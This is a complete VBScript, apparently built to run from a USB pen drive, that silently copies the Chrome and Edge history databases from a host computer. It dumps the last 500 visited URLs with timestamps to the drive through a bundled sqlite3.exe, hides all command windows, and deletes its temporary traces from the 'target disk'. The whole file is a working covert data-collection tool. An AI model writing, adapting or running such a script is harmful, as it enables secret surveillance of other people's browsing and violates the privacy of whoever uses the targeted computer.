Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objShell = CreateObject("WScript.Shell")

' Set folder paths relative to your USB pen drive location
scriptDir = objFSO.GetParentFolderName(WScript.ScriptFullName) & "\"
outputFile = scriptDir & "Raw_BrowserHistory.txt"

localAppData = objShell.ExpandEnvironmentStrings("%LocalAppData%")
tempFolder = objShell.ExpandEnvironmentStrings("%TEMP%") & "\"
sqlInitFile = tempFolder & "init.sql"

' Emergency exit if sqlite3.exe is missing from the folder
If Not objFSO.FileExists(scriptDir & "sqlite3.exe") Then WScript.Quit

' Initialize a clean destination file on your pen drive
Set objOutFile = objFSO.CreateTextFile(outputFile, True)
objOutFile.Close

' --- PROCESS GOOGLE CHROME ---
chromePath = localAppData & "\Google\Chrome\User Data\Default\History"
If objFSO.FileExists(chromePath) Then
    WriteSqlScript "=== GOOGLE CHROME HISTORY ===", outputFile
    ExecuteDatabaseDump chromePath, "ch_hist"
End If

' --- PROCESS MICROSOFT EDGE ---
edgePath = localAppData & "\Microsoft\Edge\User Data\Default\History"
If objFSO.FileExists(edgePath) Then
    WriteSqlScript "=== MICROSOFT EDGE HISTORY ===", outputFile
    ExecuteDatabaseDump edgePath, "edge_hist"
End If

' Erase internal runtime script data from the host computer
If objFSO.FileExists(sqlInitFile) Then objFSO.DeleteFile sqlInitFile, True
WScript.Quit

' --- GENERATE INTERNAL SQL INSTRUCTIONS ---
Sub WriteSqlScript(sectionHeader, logPath)
    ' Replace backslashes with forward slashes for SQLite path compliance
    Dim safeLogPath
    safeLogPath = Replace(logPath, "\", "/")

    Set objSqlFile = objFSO.CreateTextFile(sqlInitFile, True)
    objSqlFile.WriteLine ".mode list"
    objSqlFile.WriteLine ".separator "" | """
    objSqlFile.WriteLine ".output """ & safeLogPath & """"
    objSqlFile.WriteLine "SELECT '" & sectionHeader & "';"
    
    ' SQL Query with internal row numbering
    objSqlFile.WriteLine "SELECT row_number() OVER (ORDER BY last_visit_time DESC) || '. ' || datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime'), url FROM urls ORDER BY last_visit_time DESC LIMIT 500;"
    
    objSqlFile.WriteLine ".exit"
    objSqlFile.Close
End Sub

' --- CORE BACKGROUND EXTRACTION SYSTEM ---
Sub ExecuteDatabaseDump(dbSourcePath, tempName)
    Dim tDb, runCommand
    tDb = tempFolder & tempName
    
    ' Clear residual file configurations
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
    
    ' Copy database to bypass active browser profile locks
    objFSO.CopyFile dbSourcePath, tDb, True
    
    ' Execute sqlite3 natively without any Windows shell redirection symbols
    runCommand = """" & scriptDir & "sqlite3.exe"" """ & tDb & """ "".read '" & Replace(sqlInitFile, "\", "/") & "'"""
    
    ' Argument 0 hides all shell windows completely
    objShell.Run runCommand, 0, True
    
    ' Wipe the temp file replica from target disk memory storage
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
End Sub
